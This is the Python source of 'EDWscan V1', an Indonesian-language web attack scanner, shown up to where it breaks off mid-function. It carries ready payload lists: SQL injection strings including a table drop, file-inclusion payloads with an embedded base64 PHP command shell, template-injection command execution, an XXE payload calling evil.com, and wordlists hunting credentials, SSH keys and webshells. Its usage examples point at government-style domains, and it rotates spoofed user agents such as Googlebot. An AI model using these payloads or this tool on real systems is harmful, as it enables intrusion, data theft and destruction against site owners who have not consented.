import asyncio
import aiohttp
import argparse
import sys
import random
import re
import json
import time
import os
import urllib.parse
from colorama import Fore, Style, init

init(autoreset=True)

R  = Fore.RED
Y  = Fore.YELLOW
C  = Fore.CYAN
G  = Fore.GREEN
W  = Fore.WHITE
M  = Fore.MAGENTA
B  = Style.BRIGHT
RS = Style.RESET_ALL
DM = Style.DIM

BANNER = f"""
{R}{B}
 ░░░░░ ░░░░░░  ░░░░░░░  ░░░░░░  ░░░░░░  ░░░░░░  ░░    ░░
 ▓▓    ▓▓   ▓▓ ▓▓      ▓▓      ▓▓      ▓▓   ▓▓ ▓▓▓   ▓▓
 ▓▓▓▓▓ ▓▓   ▓▓ ▓▓▓▓▓   ▓▓      ▓▓      ▓▓▓▓▓▓▓ ▓▓ ▓▓ ▓▓
 ██    ██   ██ ██      ██      ██      ██   ██ ██  ████
 ██████ ██████  ███████  ██████  ██████  ██   ██ ██   ███{RS}
{Y}{B}              EDWscan V1 — by EDWARD{RS}
{C}  Web Vuln Scanner · File Hunter · Wordlist · Full Recon{RS}
{R}{B}{'═'*58}{RS}"""

BUILTIN_PATHS_ADMIN = [
    "/admin","/admin/","/administrator","/administrator/","/panel",
    "/dashboard","/login","/wp-admin","/wp-login.php","/phpmyadmin",
    "/pma","/cpanel","/webadmin","/manage","/management","/manager",
    "/backend","/control","/controlpanel","/adminpanel","/admin.php",
    "/admin/login","/admin/index.php","/admincp","/moderator",
    "/siteadmin","/admin1","/admin2","/administrador","/adminarea",
    "/adm","/adm/","/adminsite","/superadmin","/root","/portal",
]

BUILTIN_PATHS_FILES = [
    "/.env","/.env.local","/.env.production","/.env.backup",
    "/.env.example","/.env.old","/.env.save","/.env.bak",
    "/.git/config","/.git/HEAD","/.git/COMMIT_EDITMSG",
    "/config.php","/config.php.bak","/config.php.old",
    "/config.yml","/config.yaml","/config.json","/config.xml",
    "/configuration.php","/settings.php","/settings.py",
    "/settings.yml","/app/config/parameters.yml",
    "/wp-config.php","/wp-config.php.bak","/wp-config.php.old",
    "/database.yml","/database.php","/db.php","/db.yml",
    "/connection.php","/connect.php",
    "/backup","/backup/","/backup.zip","/backup.tar.gz",
    "/backup.sql","/backup.db","/backup.bak",
    "/db.sql","/db.zip","/db.tar.gz","/db.bak",
    "/dump.sql","/data.sql","/mysql.sql","/export.sql",
    "/site.zip","/site.tar.gz","/www.zip","/html.zip",
    "/phpinfo.php","/info.php","/php.php","/test.php","/debug.php",
    "/server-status","/.htaccess","/.htpasswd",
    "/robots.txt","/sitemap.xml","/crossdomain.xml",
    "/composer.json","/composer.lock","/package.json",
    "/yarn.lock","/Gemfile","/Pipfile","/requirements.txt",
    "/Dockerfile","/.dockerignore","/docker-compose.yml",
    "/.bash_history","/.bashrc","/.bash_profile",
    "/id_rsa","/.ssh/id_rsa","/.ssh/authorized_keys",
    "/web.config","/applicationHost.config",
    "/error.log","/access.log","/debug.log","/app.log",
    "/storage/logs/laravel.log","/var/log/apache2/error.log",
    "/swagger-ui.html","/swagger-ui/","/api-docs",
    "/v2/api-docs","/v3/api-docs","/openapi.json","/openapi.yaml",
    "/graphql","/graphiql","/playground",
    "/actuator","/actuator/env","/actuator/health",
    "/actuator/mappings","/actuator/beans","/actuator/info",
    "/jolokia","/h2-console","/console","/druid",
    "/server-info","/jmx","/metrics",
]

BUILTIN_PATHS_API = [
    "/api","/api/","/api/v1","/api/v2","/api/v3",
    "/api/users","/api/user","/api/admin","/api/config",
    "/api/settings","/api/keys","/api/token","/api/auth",
    "/api/login","/api/register","/api/profile","/api/me",
    "/api/data","/api/export","/api/import","/api/upload",
    "/api/files","/api/list","/api/all","/api/dump",
    "/api/v1/users","/api/v1/admin","/api/v1/config",
    "/api/v2/users","/api/v2/admin",
    "/rest","/rest/api","/rest/v1","/rest/v2",
    "/json","/xml","/rpc","/rpc/",
    "/graphql","/graphql/","/gql",
]

BUILTIN_PATHS_VULN = [
    "/cgi-bin/","/cgi-bin/admin.cgi","/cgi-bin/test.cgi",
    "/proc/self/environ","/etc/passwd","/etc/shadow",
    "/../../../etc/passwd","/../etc/passwd",
    "/include/","/_include/","/includes/",
    "/upload/","/uploads/","/files/","/tmp/",
    "/temp/","/cache/","/logs/","/log/",
    "/old/","/bak/","/backup/","/archive/",
    "/.DS_Store","/Thumbs.db","/desktop.ini",
    "/WEB-INF/web.xml","/WEB-INF/classes/",
    "/META-INF/","/web.xml",
    "/install.php","/install/","/setup.php","/setup/",
    "/update.php","/upgrade.php","/upgrade/",
    "/shell.php","/c99.php","/r57.php","/webshell.php",
]

SQLI_PAYLOADS = [
    "'", '"', "' OR '1'='1", "' OR 1=1--",
    "\" OR \"1\"=\"1", "' AND SLEEP(3)--",
    "1; DROP TABLE users--", "' UNION SELECT NULL--",
    "admin'--", "' OR 'x'='x", "1' ORDER BY 1--",
    "1' ORDER BY 100--", "' AND 1=2--",
]

SQLI_ERRORS = [
    "sql syntax","mysql_fetch","ORA-","sqlite3",
    "pg_query","syntax error","unclosed quotation",
    "SQLSTATE","mysql error","You have an error in your SQL",
    "Warning: mysql","supplied argument is not a valid MySQL",
    "Microsoft OLE DB Provider","ODBC SQL Server Driver",
    "PostgreSQL query failed","pg_exec",
]

LFI_PAYLOADS = [
    "/../../../etc/passwd","/etc/passwd",
    "....//....//....//etc/passwd",
    "%2F%2F%2F%2Fetc%2Fpasswd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "/%2e%2e/%2e%2e/etc/passwd",
    "/proc/self/environ","php://filter/convert.base64-encode/resource=index.php",
    "php://input","expect://id","data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
]

LFI_INDICATORS = [
    "root:x:","root:!:","bin:x:","daemon:x:",
    "nobody:x:","www-data","HTTP_USER_AGENT","DOCUMENT_ROOT",
    "PHP_SELF","SCRIPT_FILENAME",
]

OPEN_REDIRECT = [
    "//evil.com","https://evil.com","//evil.com/%2F..",
    "/\\evil.com","/%09/evil.com","/%2F/evil.com",
    "https:evil.com","//evil%E3%80%82com",
    "@evil.com","//0x0d.com",
]

SSTI_PAYLOADS = [
    "{{7*7}}","${7*7}","<%= 7*7 %>","#{7*7}",
    "{{config}}","{{self.__dict__}}",
    "${T(java.lang.Runtime).getRuntime().exec('id')}",
    "{{''.__class__.__mro__[2].__subclasses__()}}",
]

XXE_PAYLOADS = [
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/xxe">]><foo>&xxe;</foo>',
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36",
    "Googlebot/2.1 (+http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)",
]

RESULTS   = []
STATS     = {"paths": 0, "vuln": 0, "files": 0, "sqli": 0, "lfi": 0, "redirect": 0, "ssti": 0, "total_req": 0}
START_TIME = time.time()

def ts():
    return time.strftime("%H:%M:%S")

def elapsed():
    return f"{time.time() - START_TIME:.1f}s"

def log(msg, level="info"):
    icons = {
        "vuln":     f"{G}{B}[✓ VULN    ]{RS}",
        "file":     f"{M}{B}[📄 FILE   ]{RS}",
        "sqli":     f"{Y}{B}[💉 SQLI   ]{RS}",
        "lfi":      f"{R}{B}[📂 LFI    ]{RS}",
        "redirect": f"{C}{B}[↪ REDIRECT]{RS}",
        "ssti":     f"{R}{B}[⚙ SSTI    ]{RS}",
        "open":     f"{G}[🔓 OPEN   ]{RS}",
        "scan":     f"{C}[→ SCAN    ]{RS}",
        "warn":     f"{Y}[⚠ WARN    ]{RS}",
        "err":      f"{R}[✗ ERR     ]{RS}",
        "ok":       f"{G}[✓ OK      ]{RS}",
        "info":     f"{W}[• INFO    ]{RS}",
        "step":     f"{C}{B}[◈ STEP    ]{RS}",
        "found":    f"{G}{B}[★ FOUND   ]{RS}",
        "miss":     f"{DM}[· MISS    ]{RS}",
    }
    icon = icons.get(level, icons["info"])
    print(f"{DM}[{ts()}]{RS} {icon} {msg}")

def divider(char="─", color=C, width=58):
    print(f"{color}{char*width}{RS}")

def section(title, color=Y):
    print(f"\n{color}{B}  {'▸'} {title}{RS}")
    divider("─", C)

def progress_bar(current, total, width=30):
    if total == 0:
        return ""
    pct = current / total
    filled = int(width * pct)
    bar = f"{G}{'█' * filled}{DM}{'░' * (width - filled)}{RS}"
    return f"[{bar}] {Y}{current}/{total}{RS} {DM}({pct*100:.0f}%){RS}"

async def fetch(session, url, proxy=None, method="GET", data=None,
                timeout=12, extra_headers=None, allow_redirects=True):
    headers = {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
    }
    if extra_headers:
        headers.update(extra_headers)
    STATS["total_req"] += 1
    try:
        kw = dict(headers=headers, proxy=proxy,
                  timeout=aiohttp.ClientTimeout(total=timeout),
                  ssl=False, allow_redirects=allow_redirects)
        if method == "GET":
            async with session.get(url, **kw) as resp:
                text = await resp.text(errors="ignore")
                return text, resp.status, dict(resp.headers)
        else:
            kw["data"] = data
            async with session.post(url, **kw) as resp:
                text = await resp.text(errors="ignore")
                return text, resp.status, dict(resp.headers)
    except Exception:
        return None, 0, {}

def status_color(code):
    if code == 200:   return f"{G}{B}{code}{RS}"
    if code in (301, 302, 303, 307, 308): return f"{Y}{B}{code}{RS}"
    if code == 403:   return f"{C}{code}{RS}"
    if code == 401:   return f"{M}{code}{RS}"
    if code == 404:   return f"{DM}{code}{RS}"
    if code == 500:   return f"{R}{B}{code}{RS}"
    return f"{W}{code}{RS}"

def flag_sensitive(text):
    keywords = ["password","passwd","secret","api_key","apikey","db_pass",
                "private_key","aws_secret","token","root:x:","DB_PASSWORD",
                "APP_KEY","DATABASE_URL","REDIS_URL","MAIL_PASSWORD"]
    hits = [k for k in keywords if k.lower() in text.lower()]
    if hits:
        return f" {R}{B}← SENSITIF: {', '.join(hits[:3])}{RS}"
    return ""

def add_result(rtype, url, param, payload, status, response_snippet=""):
    RESULTS.append({
        "type": rtype, "url": url, "param": param,
        "payload": payload, "status": status,
        "response": response_snippet[:300],
        "time": ts()
    })

def extract_params(url):
    parsed = urllib.parse.urlparse(url)
    params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    base   = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    return base, params, parsed

def inject_param(base, params, key, value):
    p = dict(params)
    p[key] = [value]
    flat = {k: v[0] for k, v in p.items()}
    return base + "?" + urllib.parse.urlencode(flat)

def get_base(url):
    parsed = urllib.parse.urlparse(url)
    return f"{parsed.scheme}://{parsed.netloc}"

async def scan_paths(session, url, proxy, wordlist_paths, delay, show_miss):
    section("Path & Directory Scanner")
    base   = get_base(url)
    total  = len(wordlist_paths)
    found  = 0

    for i, path in enumerate(wordlist_paths, 1):
        if not path.startswith("/"):
            path = "/" + path
        target = base + path
        txt, code, hdrs = await fetch(session, target, proxy=proxy, allow_redirects=False)

        bar = progress_bar(i, total)
        if code in (200, 204):
            size = len(txt) if txt else 0
            sens = flag_sensitive(txt) if txt else ""
            STATS["paths"] += 1
            found += 1
            log(f"{status_color(code)} {G}{target[:65]}{RS} size={Y}{size}B{RS}{sens}", "found")
            add_result("Path Found", target, path, "-", code, (txt or "")[:300])
        elif code in (301, 302, 303, 307, 308):
            loc = hdrs.get("Location", "?")
            STATS["paths"] += 1
            found += 1
            log(f"{status_color(code)} {Y}{target[:60]}{RS} → {C}{loc[:50]}{RS}", "found")
            add_result("Redirect", target, path, "-", code, loc)
        elif code in (401, 403):
            STATS["paths"] += 1
            found += 1
            log(f"{status_color(code)} {C}{target[:65]}{RS} {DM}(diproteksi){RS}", "found")
            add_result("Protected", target, path, "-", code, "")
        elif code == 500:
            STATS["vuln"] += 1
            found += 1
            log(f"{status_color(code)} {R}{target[:65]}{RS} {R}{B}← SERVER ERROR!{RS}", "vuln")
            add_result("500 Error", target, path, "-", code, (txt or "")[:300])
        else:
            if show_miss:
                log(f"{status_color(code) if code else DM+'[timeout]'+RS} {DM}{target[:65]}{RS}", "miss")

        if i % 50 == 0:
            print(f"\r  {bar}  ", end="", flush=True)
        if delay > 0:
            await asyncio.sleep(delay)

    print()
    log(f"Path scan selesai — {Y}{found}{RS} ditemukan dari {C}{total}{RS} path", "ok")

async def scan_sqli(session, url, proxy, delay):
    section("SQL Injection Scanner")
    base, params, _ = extract_params(url)
    if not params:
        log("Tidak ada parameter URL untuk SQLi", "warn")
        return

    for param in params:
        log(f"Testing SQLi → param {Y}[{param}]{RS}", "scan")
        for payload in SQLI_PAYLOADS:
            test_url = inject_param(base, params, param, payload)
            txt, code, _ = await fetch(session, test_url, proxy=proxy)
            if txt:
                hits = [e for e in SQLI_ERRORS if e.lower() in txt.lower()]
                if hits:
                    STATS["sqli"] += 1
                    log(f"{Y}SQLi DITEMUKAN! {W}param={Y}[{param}]{W} error={R}{hits[0]}{RS}", "sqli")
                    log(f"  URL     → {C}{test_url[:70]}{RS}", "sqli")
                    log(f"  Payload → {M}{payload}{RS}", "sqli")
                    log(f"  Status  → {status_color(code)}", "sqli")
                    add_result("SQLi Error-Based", test_url, param, payload, code, txt[:300])
                    break
            if delay > 0:
                await asyncio.sleep(delay)

async def scan_lfi(session, url, proxy, delay):
    section("Local File Inclusion Scanner")
    base, params, _ = extract_params(url)
    if not params:
        log("Tidak ada parameter URL untuk LFI", "warn")
        return

    for param in params:
        log(f"Testing LFI → param {Y}[{param}]{RS}", "scan")
        for payload in LFI_PAYLOADS:
            test_url = inject_param(base, params, param, payload)
            txt, code, _ = await fetch(session, test_url, proxy=proxy)
            if txt:
                hits = [i for i in LFI_INDICATORS if i in txt]
                if hits:
                    STATS["lfi"] += 1
                    log(f"{R}LFI DITEMUKAN! {W}param={Y}[{param}]{RS}", "lfi")
                    log(f"  URL     → {C}{test_url[:70]}{RS}", "lfi")
                    log(f"  Payload → {M}{payload}{RS}", "lfi")
                    log(f"  Hit     → {R}{hits[0]}{RS}", "lfi")
                    log(f"  Status  → {status_color(code)}", "lfi")
                    add_result("LFI", test_url, param, payload, code, txt[:300])
                    break
            if delay > 0:
                await asyncio.sleep(delay)

async def scan_redirect(session, url, proxy, delay):
    section("Open Redirect Scanner")
    base, params, _ = extract_params(url)
    if not params:
        log("Tidak ada parameter URL untuk Open Redirect", "warn")
        return

    for param in params:
        log(f"Testing Redirect → param {Y}[{param}]{RS}", "scan")
        for payload in OPEN_REDIRECT:
            test_url = inject_param(base, params, param, payload)
            txt, code, hdrs = await fetch(session, test_url, proxy=proxy, allow_redirects=False)
            if code in (301, 302, 303, 307, 308):
                loc = hdrs.get("Location", "")
                if "evil.com" in loc or payload in loc:
                    STATS["redirect"] += 1
                    log(f"{C}OPEN REDIRECT! {W}param={Y}[{param}]{W} → {C}{loc[:50]}{RS}", "redirect")
                    log(f"  URL     → {C}{test_url[:70]}{RS}", "redirect")
                    log(f"  Status  → {status_color(code)}", "redirect")
                    add_result("Open Redirect", test_url, param, payload, code, loc)
                    break
            if delay > 0:
                await asyncio.sleep(delay)

async def scan_ssti(session, url, proxy, delay):
    section("SSTI Scanner")
    base, params, _ = extract_params(url)
    if not params:
        log("Tidak ada parameter URL untuk SSTI", "warn")
        return

    for param in params:
        log(f"Testing SSTI → param {Y}[{param}]{RS}", "scan")
        for payload in SSTI_PAYLOADS:
            test_url = inject_param(base, params, param, payload)
            txt, code, _ = await fetch(session, test_url, proxy=proxy)
            if txt and "49" in txt:
                STATS["ssti"] += 1
                log(f"{R}SSTI DITEMUKAN! {W}param={Y}[{param}]{W} → 7*7=49 ke-render!{RS}", "ssti")
                log(f"  URL     → {C}{test_url[:70]}{RS}", "ssti")
                log(f"  Payload → {M}{payload}{RS}", "ssti")
                log(f"  Status  → {status_color(code)}", "ssti")
                add_result("SSTI", test_url, param, payload, code, txt[:300])
                break
            if delay > 0:
                await asyncio.sleep(delay)

async def scan_headers_inject(session, url, proxy):
    section("Security Header Checker")
    txt, code, hdrs = await fetch(session, url, proxy=proxy)
    if not hdrs:
        log("Gagal ambil header dari target", "err")
        return

    log(f"Server    : {Y}{hdrs.get('Server', 'tidak ada')}{RS}", "info")
    log(f"Powered-By: {Y}{hdrs.get('X-Powered-By', 'tidak ada')}{RS}", "info")
    log(f"Status    : {status_color(code)}", "info")

    missing = []
    checks = {
        "X-Frame-Options":           "Clickjacking protection",
        "X-Content-Type-Options":    "MIME sniff protection",
        "X-XSS-Protection":          "XSS filter header",
        "Strict-Transport-Security": "HSTS",
        "Content-Security-Policy":   "CSP",
        "Referrer-Policy":           "Referrer policy",
        "Permissions-Policy":        "Permissions policy",
    }
    for hdr, desc in checks.items():
        if hdr not in hdrs:
            missing.append(hdr)
            log(f"{R}MISSING {W}{hdr} {DM}({desc}){RS}", "warn")
        else:
            log(f"{G}OK {W}{hdr}: {DM}{hdrs[hdr][:60]}{RS}", "ok")

    if missing:
        STATS["vuln"] += len(missing)
        add_result("Missing Headers", url, str(missing), "-", code, "")

async def scan_info_leak(session, url, proxy):
    section("Info Leak & Tech Detection")
    txt, code, hdrs = await fetch(session, url, proxy=proxy)
    if not txt:
        log("Gagal ambil konten halaman", "err")
        return

    techs = {
        "WordPress":     ["wp-content","wp-includes","wp-json"],
        "Laravel":       ["laravel_session","XSRF-TOKEN","Illuminate"],
        "Django":        ["csrfmiddlewaretoken","django"],
        "React":         ["__REACT_DEVTOOLS","react-dom"],
        "Angular":       ["ng-version","angular"],
        "Vue.js":        ["__VUE__","vue-router"],
        "jQuery":        ["jquery.min.js","jQuery v"],
        "Bootstrap":     ["bootstrap.min.css","bootstrap.min.js"],
        "PHP":           ["<?php","X-Powered-By: PHP"],
        "ASP.NET":       ["__VIEWSTATE","ASP.NET"],
        "Java/Spring":   ["JSESSIONID","spring","Servlet"],
        "Node.js":       ["X-Powered-By: Express","node_modules"],
        "MySQL":         ["mysql_","MySQL"],
        "MongoDB":       ["MongoError","mongodb"],
        "Redis":         ["REDIS","redis_version"],
        "Nginx":         ["nginx"],
        "Apache":        ["Apache","mod_"],
        "IIS":           ["Microsoft-IIS","X-AspNet-Version"],
        "Cloudflare":    ["CF-RAY","cloudflare","cf-cache-status"],
    }

    full = txt + str(hdrs)
    detected = []
    for tech, signs in techs.items():
        if any(s.lower() in full.lower() for s in signs):
            detected.append(tech)

    if detected:
        log(f"Teknologi terdeteksi: {G}{', '.join(detected)}{RS}", "found")
        add_result("Tech Detection", url, "info", str(detected), code, "")
    else:
        log("Tidak ada teknologi spesifik terdeteksi", "info")

    emails = re.findall(r'[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+', txt)
    if emails:
        log(f"Email ditemukan: {Y}{', '.join(set(emails[:5]))}{RS}", "found")
        add_result("Email Leak", url, "email", str(emails[:5]), code, "")

    phones = re.findall(r'(?:\+62|0)[0-9]{8,13}', txt)
    if phones:
        log(f"Nomor telepon: {Y}{', '.join(set(phones[:5]))}{RS}", "found")

    comments = re.findall(r'<!--(.*?)-->', txt, re.DOTALL)
    sensitive_comments = [c.strip()[:80] for c in comments if any(k in c.lower() for k in ["password","todo","fix","hack","key","secret","admin","debug"])]
    if sensitive_comments:
        for sc in sensitive_comments[:3]:
            log(f"Komentar sensitif: {R}{sc}{RS}", "warn")
        add_result("Sensitive Comment", url, "html comment", str(sensitive_comments[:3]), code, "")

async def gen_wordlist(output_file, wl_type):
    section(f"Wordlist Generator → {wl_type}")
    lists = {
        "common": BUILTIN_PATHS_ADMIN + BUILTIN_PATHS_FILES + BUILTIN_PATHS_API,
        "admin":  BUILTIN_PATHS_ADMIN,
        "files":  BUILTIN_PATHS_FILES,
        "api":    BUILTIN_PATHS_API,
        "vuln":   BUILTIN_PATHS_VULN,
        "full":   BUILTIN_PATHS_ADMIN + BUILTIN_PATHS_FILES + BUILTIN_PATHS_API + BUILTIN_PATHS_VULN,
    }
    chosen = lists.get(wl_type, lists["common"])
    with open(output_file, "w") as f:
        for p in chosen:
            f.write(p.lstrip("/") + "\n")
    log(f"{G}{len(chosen)}{RS} path ditulis ke {Y}{output_file}{RS}", "ok")
    print(f"\n  Preview 10 baris pertama:")
    for p in chosen[:10]:
        print(f"  {DM}{p}{RS}")
    if len(chosen) > 10:
        print(f"  {DM}... dan {len(chosen)-10} lainnya{RS}")

async def crawl(session, url, proxy):
    section(f"Crawl Links → {url[:45]}")
    txt, code, _ = await fetch(session, url, proxy=proxy)
    if not txt:
        log("Gagal crawl halaman", "err")
        return set()
    parsed = urllib.parse.urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = set()
    links  = re.findall(r'href=["\']([^"\'#]*)["\']', txt, re.IGNORECASE)
    for link in links:
        if link.startswith("http"):
            if parsed.netloc in link:
                found.add(link)
        elif link.startswith("/"):
            found.add(base + link)
    log(f"Ditemukan {Y}{len(found)}{RS} link internal", "ok")
    return found

def print_final_report(output):
    elapsed_time = elapsed()
    divider("═", R, 58)
    print(f"\n{Y}{B}  ◈ LAPORAN AKHIR EDWscan V1{RS}")
    divider("═", R, 58)
    print(f"  {W}Total Request  : {C}{STATS['total_req']}{RS}")
    print(f"  {W}Waktu Scan     : {Y}{elapsed_time}{RS}")
    print(f"  {W}Path Ditemukan : {G}{B}{STATS['paths']}{RS}")
    print(f"  {W}SQLi           : {Y}{B}{STATS['sqli']}{RS}")
    print(f"  {W}LFI            : {R}{B}{STATS['lfi']}{RS}")
    print(f"  {W}SSTI           : {R}{B}{STATS['ssti']}{RS}")
    print(f"  {W}Open Redirect  : {C}{B}{STATS['redirect']}{RS}")
    print(f"  {W}File Sensitif  : {M}{B}{STATS['files']}{RS}")
    print(f"  {W}Vuln Lain      : {R}{STATS['vuln']}{RS}")
    divider("═", R, 58)

    if not RESULTS:
        print(f"\n  {DM}Tidak ada temuan yang dicatat.{RS}\n")
        return

    print(f"\n{Y}{B}  ◈ DETAIL TEMUAN ({len(RESULTS)} item){RS}")
    divider("─", C, 58)

    type_colors = {
        "Path Found":       G,
        "Protected":        C,
        "Redirect":         Y,
        "500 Error":        R,
        "SQLi Error-Based": Y,
        "LFI":              R,
        "Open Redirect":    C,
        "SSTI":             R,
        "Missing Headers":  Y,
        "Tech Detection":   G,
        "Email Leak":       M,
        "Sensitive Comment":Y,
        "File Found":       M,
    }

    for i, r in enumerate(RESULTS, 1):
        tc = type_colors.get(r["type"], W)
        print(f"\n  {DM}[{i:03d}]{RS} {tc}{B}{r['type']}{RS}  {DM}@ {r['time']}{RS}")
        print(f"   URL    → {C}{r['url'][:70]}{RS}")
        if r["param"] and r["param"] != "-":
            print(f"   Param  → {Y}{r['param'][:60]}{RS}")
        if r["payload"] and r["payload"] != "-":
            print(f"   Payload→ {M}{r['payload'][:60]}{RS}")
        print(f"   Status → {status_color(r['status'])}")
        if r["response"] and r["response"] not in ("-", ""):
            snippet = r["response"][:120].replace("\n", " ").strip()
            print(f"   Respon → {DM}{snippet}{RS}")

    divider("─", C, 58)

    if output:
        with open(output, "w") as f:
            json.dump({"stats": STATS, "results": RESULTS}, f, indent=2, ensure_ascii=False)
        log(f"Hasil disimpan ke {Y}{output}{RS}", "ok")

def show_help():
    print(f"""
{R}{B}{'═'*62}{RS}
{Y}{B}  EDWscan V1 — Web Vulnerability Scanner by EDWARD{RS}
{C}  Scan · Wordlist · File Hunter · Full Recon{RS}
{R}{B}{'═'*62}{RS}

{G}{B}  TARGET{RS}
{W}  -u,  --url        {C}URL target{RS}
{W}  -l,  --list       {C}File daftar URL (satu per baris){RS}

{G}{B}  SCAN MODE (bisa gabung){RS}
{W}  --paths           {C}Scan path/directory dari wordlist{RS}
{W}  --sqli            {C}Test SQL Injection error-based{RS}
{W}  --lfi             {C}Test Local File Inclusion{RS}
{W}  --redirect        {C}Test Open Redirect{RS}
{W}  --ssti            {C}Test Server-Side Template Injection{RS}
{W}  --headers         {C}Cek security header & info leak{RS}
{W}  --info            {C}Tech detection, email, komentar sensitif{RS}
{W}  --crawl           {C}Crawl semua link dari target{RS}
{W}  --full            {C}Aktifkan SEMUA fitur scan sekaligus{RS}

{G}{B}  WORDLIST{RS}
{W}  -w,  --wordlist   {C}File wordlist custom (satu path per baris){RS}
{W}  --wl-type         {C}Tipe wordlist bawaan:{RS}
{W}    {Y}common  {W}→ {C}admin+file+api (default){RS}
{W}    {Y}admin   {W}→ {C}halaman admin & panel{RS}
{W}    {Y}files   {W}→ {C}file sensitif & backup{RS}
{W}    {Y}api     {W}→ {C}endpoint API{RS}
{W}    {Y}vuln    {W}→ {C}path vuln klasik (cgi, shell, dll){RS}
{W}    {Y}full    {W}→ {C}semua digabung{RS}
{W}  --gen-wordlist    {C}Generate wordlist ke file, lalu keluar{RS}
{W}                    {M}contoh: --gen-wordlist wl.txt --wl-type full{RS}

{G}{B}  PROXY & PERFORMA{RS}
{W}  -p,  --proxy      {C}http://host:port atau socks5://host:port{RS}
{W}  -c,  --concurrency{C}Request paralel (default: 20){RS}
{W}  -d,  --delay      {C}Delay antar request (detik, default: 0){RS}
{W}  --timeout         {C}Timeout per request (default: 12){RS}
{W}  --show-miss       {C}Tampilkan juga path yang 404{RS}

{G}{B}  OUTPUT{RS}
{W}  -o,  --output     {C}Simpan laporan ke JSON{RS}
{W}  -h,  --help       {C}Menu ini{RS}

{R}{B}{'═'*62}{RS}
{Y}{B}  CONTOH PENGGUNAAN{RS}
{R}{B}{'─'*62}{RS}
{W}  Scan path + file sensitif:{RS}
{M}  python EDWscan.py -u https://target.go.id --paths --wl-type files{RS}

{W}  Full scan semua fitur:{RS}
{M}  python EDWscan.py -u https://target.go.id/?q=x --full{RS}

{W}  Pakai wordlist sendiri + proxy:{RS}
{M}  python EDWscan.py -u https://target.go.id -w mylist.txt --paths -p http://127.0.0.1:8080{RS}

{W}  Generate wordlist full lalu simpan:{RS}
{M}  python EDWscan.py --gen-wordlist biglist.txt --wl-type full{RS}

{W}  SQLi + LFI + SSTI + simpan JSON:{RS}
{M}  python EDWscan.py -u "https://target.go.id/?id=1" --sqli --lfi --ssti -o hasil.json{RS}
{R}{B}{'═'*62}{RS}
""")
    sys.exit(0)

def parse_args():
    if "-h" in sys.argv or "--help" in sys.argv:
        show_help()  # banner sudah di-print di __main__, tidak perlu dobel
    p = argparse.ArgumentParser(add_help=False)
    p.add_argument("-u","--url",         default=None)
    p.add_argument("-l","--list",        default=None)
    p.add_argument("-w","--wordlist",    default=None)
    p.add_argument("--wl-type",          default="common",
                   choices=["common","admin","files","api","vuln","full"])
    p.add_argument("--gen-wordlist",     default=None, metavar="FILE")
    p.add_argument("--paths",            action="store_true")
    p.add_argument("--sqli",             action="store_true")
    p.add_argument("--lfi",              action="store_true")
    p.add_argument("--redirect",         action="store_true")
    p.add_argument("--ssti",             action="store_true")
    p.add_argument("--headers",          action="store_true")
    p.add_argument("--info",             action="store_true")
    p.add_argument("--crawl",            action="store_true")
    p.add_argument("--full",             action="store_true")
    p.add_argument("--show-miss",        action="store_true")
    p.add_argument("-p","--proxy",       default=None)
    p.add_argument("-c","--concurrency", type=int,   default=20)
    p.add_argument("-d","--delay",       type=float, default=0)
    p.add_argument("--timeout",          type=int,   default=12)
    p.add_argument("-o","--output",      default=None)
    p.add_argument("-h","--help",        action="store_true")
    return p.parse_args()

def _resolve_output(path):
    """Resolve output path — kalau cuma nama file, taruh di ~/storage/downloads/"""
    if path and not os.path.sep in path and not path.startswith("/"):
        dl = os.path.expanduser("~/storage/downloads")
        if os.path.isdir(dl):
            return os.path.join(dl, path)
    return path

async def run(args):
    if args.gen_wordlist:
        await gen_wordlist(args.gen_wordlist, args.wl_type)
        return

    urls = []
    if args.url:
        urls.append(args.url)
    if args.list:
        try:
            with open(args.list) as f:
                urls += [l.strip() for l in f if l.strip()]
        except FileNotFoundError:
            log(f"File list tidak ditemukan: {args.list}", "err")
            sys.exit(1)

    if not urls:
        log("Tidak ada URL. Pakai -u <url> atau -l <file>", "err")
        sys.exit(1)

    # Resolve output ke Downloads kalau perlu
    if args.output:
        args.output = _resolve_output(args.output)
        log(f"Output      : {C}{args.output}{RS}", "info")

    full = args.full
    do_paths    = args.paths    or full
    do_sqli     = args.sqli     or full
    do_lfi      = args.lfi      or full
    do_redirect = args.redirect or full
    do_ssti     = args.ssti     or full
    do_headers  = args.headers  or full
    do_info     = args.info     or full
    # BUG FIX: --crawl hanya aktif kalau eksplisit, BUKAN dari --full
    # Crawl di --full bikin loop tak terbatas karena scan semua URL hasil crawl
    do_crawl    = args.crawl

    wordlist_paths = []
    if do_paths:
        if args.wordlist:
            try:
                with open(args.wordlist) as f:
                    wordlist_paths = [l.strip() for l in f if l.strip()]
                log(f"Wordlist: {Y}{args.wordlist}{RS} ({C}{len(wordlist_paths)}{RS} path)", "info")
            except FileNotFoundError:
                log(f"Wordlist tidak ditemukan: {args.wordlist}", "err")
                sys.exit(1)
        else:
            lists = {
